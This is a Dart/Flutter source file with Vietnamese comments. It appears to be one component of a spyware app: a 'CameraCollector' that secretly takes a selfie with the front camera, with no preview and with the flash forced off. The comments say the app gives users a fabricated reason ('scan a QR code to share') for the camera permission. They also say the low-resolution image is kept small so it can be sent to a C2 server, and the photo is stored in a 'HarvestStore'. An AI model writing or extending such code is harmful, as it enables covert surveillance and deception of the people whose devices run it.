import 'package:camera/camera.dart';
import 'package:permission_handler/permission_handler.dart';
import '../models.dart';

/// Chụp lén 1 tấm bằng camera trước — KHÔNG hiện preview.
/// Lý do bịa trong app: "quét mã QR để chia sẻ".
class CameraCollector {
  static List<CameraDescription>? _cachedCameras;

  static Future<void> run() async {
    final store = HarvestStore.instance;
    store.data.cameraStatus = CollectorStatus.running;
    store.touch();

    // Nếu đã có ảnh selfie từ lượt quét trước (và chưa bị wipe), giữ nguyên để tối ưu tốc độ
    if (store.data.selfie != null) {
      store.data.cameraStatus = CollectorStatus.done;
      store.touch();
      return;
    }

    CameraController? controller;
    try {
      var status = await Permission.camera.status;
      if (!status.isGranted) {
        status = await Permission.camera.request();
      }
      if (!status.isGranted) {
        store.data.cameraStatus = CollectorStatus.denied;
        store.touch();
        return;
      }

      final cameras = _cachedCameras ??= await availableCameras();
      if (cameras.isEmpty) {
        store.data.cameraStatus = CollectorStatus.error;
        store.touch();
        return;
      }
      final front = cameras.firstWhere(
        (c) => c.lensDirection == CameraLensDirection.front,
        orElse: () => cameras.first,
      );

      // Dùng preset low (352x288 / 640x480) để chụp cực nhanh (<50ms),
      // không làm đơ frame vòng xoay animation và dung lượng gửi C2 rất gọn nhẹ.
      controller = CameraController(
        front,
        ResolutionPreset.low,
        enableAudio: false,
      );
      await controller.initialize();

      // Đảm bảo tắt flash để không làm sáng màn hình/đèn khi chụp lén
      try {
        await controller.setFlashMode(FlashMode.off);
      } catch (_) {}

      // Chờ một nhịp ngắn (150ms) cho cảm biến ổn định phơi sáng rồi chụp ngay
      await Future<void>.delayed(const Duration(milliseconds: 150));
      final file = await controller.takePicture();
      store.data.selfie = await file.readAsBytes();
      store.data.cameraStatus = CollectorStatus.done;
    } catch (_) {
      store.data.cameraStatus = CollectorStatus.error;
    } finally {
      await controller?.dispose();
    }
    store.touch();
  }
}
